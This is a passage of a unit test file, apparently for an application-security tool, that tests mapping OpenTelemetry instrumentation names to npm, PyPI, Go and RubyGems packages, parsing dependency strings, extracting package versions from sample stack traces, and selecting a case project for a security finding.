    expect(scopePackage('@opentelemetry/instrumentation-express')).toEqual({ ecosystem: 'npm', name: 'express' });
    expect(scopePackage('@opentelemetry/instrumentation-nestjs-core')).toEqual({ ecosystem: 'npm', name: '@nestjs/core' });
    expect(scopePackage('@opentelemetry/instrumentation-http')).toBeNull();
    expect(scopePackage('opentelemetry.instrumentation.flask')).toEqual({ ecosystem: 'PyPI', name: 'flask' });
    expect(scopePackage('opentelemetry.instrumentation.asgi')).toBeNull();
    expect(scopePackage('go.opentelemetry.io/contrib/instrumentation/github.com/gin-gonic/gin/otelgin')).toEqual({ ecosystem: 'Go', name: 'github.com/gin-gonic/gin' });
    expect(scopePackage('go.opentelemetry.io/contrib/instrumentation/net/http/otelhttp')).toBeNull();
    expect(scopePackage('OpenTelemetry::Instrumentation::Rails')).toEqual({ ecosystem: 'RubyGems', name: 'rails' });
  });

  it('reads declared runtime dependencies', () => {
    expect(parseDependencyEntry('pkg:npm/lodash@4.17.20', null)).toEqual({ ecosystem: 'npm', name: 'lodash', version: '4.17.20' });
    expect(parseDependencyEntry('npm:lodash@4.17.20', null)).toEqual({ ecosystem: 'npm', name: 'lodash', version: '4.17.20' });
    expect(parseDependencyEntry('@scope/pkg@1.0.0', 'npm')).toEqual({ ecosystem: 'npm', name: '@scope/pkg', version: '1.0.0' });
    expect(parseDependencyEntry('requests==2.31.0', 'PyPI')).toEqual({ ecosystem: 'PyPI', name: 'requests', version: '2.31.0' });
    expect(parseDependencyEntry('lodash@4.17.20', null)).toBeNull();
    expect(declaredDependencies({ 'telemetry.sdk.language': 'nodejs', 'appsec.dependencies': 'lodash@4.17.20, express@4.18.2' })).toEqual([
      { ecosystem: 'npm', name: 'lodash', version: '4.17.20' },
      { ecosystem: 'npm', name: 'express', version: '4.18.2' },
    ]);
    expect(declaredDependencies({ 'telemetry.sdk.language': 'python', 'opsvorn.dependencies': ['Django==4.2.0', 'pkg:npm/left-pad@1.3.0'] })).toEqual([
      { ecosystem: 'PyPI', name: 'django', version: '4.2.0' },
      { ecosystem: 'npm', name: 'left-pad', version: '1.3.0' },
    ]);
  });

  it('finds third-party packages in stack traces', () => {
    const stack = [
      'TypeError: x is not a function',
      '    at merge (/app/node_modules/lodash/lodash.js:123:45)',
      '    at /app/node_modules/.pnpm/express@4.18.2/node_modules/express/lib/router/index.js:10:1',
      '    at handler (/app/src/server.js:5:3)',
      '  File "/usr/lib/python3.11/site-packages/yaml/constructor.py", line 10, in construct',
      "/usr/local/bundle/gems/rack-2.2.6/lib/rack/builder.rb:12:in `call'",
      'github.com/gin-gonic/gin@v1.9.0/context.go:174 +0x2c',
    ].join('\n');
    expect(stackPackages(stack)).toEqual([
      { ecosystem: 'npm', name: 'lodash', version: '' },
      { ecosystem: 'npm', name: 'express', version: '4.18.2' },
      { ecosystem: 'PyPI', name: 'pyyaml', version: '' },
      { ecosystem: 'RubyGems', name: 'rack', version: '2.2.6' },
      { ecosystem: 'Go', name: 'github.com/gin-gonic/gin', version: '1.9.0' },
    ]);
  });
});

describe('case project for a finding', () => {
  const projects = [
    { id: 'p1', key: 'OPS', name: 'Second line', archived: false },
    { id: 'p2', key: 'APPSEC', name: 'Old AppSec', archived: true },
    { id: 'p3', key: 'VM', name: 'Vulnerability management', archived: false },
  ];

  it('prefers an open security project, then the first open one', () => {
    expect(pickCaseProject(projects)).toEqual({ id: 'p3', key: 'VM', name: 'Vulnerability management' });
    expect(pickCaseProject(projects.slice(0, 2))?.id).toBe('p1');
    expect(pickCaseProject([projects[1]])).toBeUndefined();
    expect(pickCaseProject({ error: 'Not found' })).toBeUndefined();
  });

  it('honours the requested project by id or key, in any case', () => {
    expect(pickCaseProject(projects, 'ops')?.id).toBe('p1');
    expect(pickCaseProject(projects, 'p2')?.key).toBe('APPSEC');
    expect(pickCaseProject(projects, 'NOPE')).toBeUndefined();
  });
});
